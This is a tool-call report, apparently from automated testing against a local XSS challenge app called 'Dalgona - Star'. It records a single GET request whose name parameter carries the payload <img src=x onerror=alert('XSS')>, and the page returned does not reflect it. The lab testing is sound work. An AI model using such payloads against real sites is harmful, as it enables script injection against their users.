# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2
- **Identifier**: test_event_handler_xss
- **Call ID**: 3KY4S6xphEj4oivIsti26QvrqnX

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: GET
query-params: name=<img src=x onerror=alert('XSS')>
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32798/page
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32798/page)
[info] request packet (228 bytes):
GET /page?name=%3Cimg+src%3Dx+onerror%3Dalert%28%27XSS%27%29%3E HTTP/1.1
Host: 127.0.0.1:32798
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:32798 is open
[info] dns: 102ns, connect: 242.395µs, server: 177.427456ms, total: 178.46921ms
[info] response: HTTP/1.0 200 OK (body size: 918)
[info] request packet [size:228] saved to /home/djx/yakit-projects/temp/http-request-3094769747.txt
[info] response packet [size:1073] saved to /home/djx/yakit-projects/temp/http-response-3193286629.txt
[info] response packet (1073 bytes):
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Tue, 08 Dec 2026 12:19:25 GMT
Content-Length: 918


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss23.css">
            <title>Dalgona - Star</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/new_star.png" alt="Start" width="150" height="150"><br>Let the game begin. Good Luck</div>
                    <input type=text name=name placeholder="Enter your name...">
                    
                </form>
            </div>
        </div>
    </html>

``````````

## STDERR

(empty)
